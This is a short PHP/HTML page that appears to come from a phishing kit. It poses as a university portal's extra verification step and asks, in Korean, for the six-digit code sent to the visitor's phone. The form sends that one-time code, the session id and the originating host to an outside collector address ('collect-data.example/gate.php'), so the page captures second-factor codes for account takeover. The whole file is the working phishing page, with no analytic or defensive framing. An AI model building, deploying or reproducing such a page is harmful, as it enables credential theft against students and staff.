<?php
session_start();
$host = strtolower($_SERVER['HTTP_HOST'] ?? 'login-univ-portal.example');
$sid  = htmlspecialchars($_GET['sid'] ?? session_id(), ENT_QUOTES);
?>
<!DOCTYPE html>
<html lang="ko">
<head>
<meta charset="utf-8">
<title>Univ Portal Verification</title>
<link rel="icon" href="/kit/favicon.ico">
<link rel="stylesheet" href="/kit/style.css">
</head>
<body>
<div class="box">
  <img src="/kit/favicon.ico" width="48" height="48" alt="">
  <h1>추가 인증</h1>
  <p class="notice">휴대폰으로 받은 인증번호 6자리를 입력하세요.</p>
  <form action="https://collect-data.example/gate.php" method="POST">
    <label>인증번호 <input name="otp" maxlength="6" inputmode="numeric"></label>
    <input type="hidden" name="step" value="2">
    <input type="hidden" name="back" value="<?= htmlspecialchars($host, ENT_QUOTES) ?>">
    <input type="hidden" name="sid" value="<?= $sid ?>">
    <button type="submit">확인</button>
  </form>
</div>
<script>window.dataLayer=window.dataLayer||[];function gtag(){dataLayer.push(arguments);}
gtag('js', new Date());
gtag('config', 'G-EXAMPLE01');</script>
</body>
</html>
